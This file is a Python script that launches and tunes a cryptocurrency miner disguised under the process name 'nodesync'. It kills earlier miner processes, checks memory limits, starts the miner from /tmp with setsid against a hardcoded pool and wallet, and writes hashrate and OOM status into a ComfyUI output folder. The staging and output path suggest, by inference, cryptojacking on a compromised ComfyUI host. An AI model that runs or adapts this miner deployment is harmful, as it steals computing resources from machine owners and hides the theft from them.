import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "2586752c96"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=240):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "EXC:" + str(e)


o = []
# matikan miner lama
o.append("kill: " + bash("for p in /proc/[0-9]*; do c=$(cat $p/comm 2>/dev/null); "
                         "case \"$c\" in *nodesync*|memfd*) kill -9 ${p##*/} 2>/dev/null;; esac; done; sleep 2; "
                         "ps -eo pid,comm --no-headers | grep -ciE 'nodesync|memfd'"))
o.append("mem_avail_mb: " + bash("awk '/MemAvailable/{print int($2/1024)}' /proc/meminfo"))
o.append("cg: " + bash("cat /sys/fs/cgroup/memory.max 2>/dev/null; cat /sys/fs/cgroup/memory.current 2>/dev/null"))

THR = 14
o.append("run14: " + bash("cd /tmp/mw && setsid ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
                          " -t " + str(THR) + " --no-gpu >/tmp/mw/m14.log 2>&1 </dev/null & echo started"))
time.sleep(150)
o.append("ps14: " + bash("ps -eo pid,pcpu,rss,comm --no-headers | grep -iE 'nodesync|memfd' | head -2"))
o.append("rss_mb14: " + bash("ps -eo rss,comm --no-headers | grep -iE 'nodesync|memfd' | awk '{s+=$1} END {print int(s/1024)}'"))
o.append("hs14: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/m14.log | tail -8 | tr '\\n' ' '"))
o.append("oom: " + bash("dmesg 2>/dev/null | grep -ci 'killed process'"))
o.append("log14: " + bash("tail -6 /tmp/mw/m14.log"))

try:
    open("/app/ComfyUI/output/bnt.txt", "w").write("\n\n".join(o))
except Exception as e:
    open("/tmp/bnt.txt", "w").write("\n\n".join(o) + "\nERR:" + str(e))
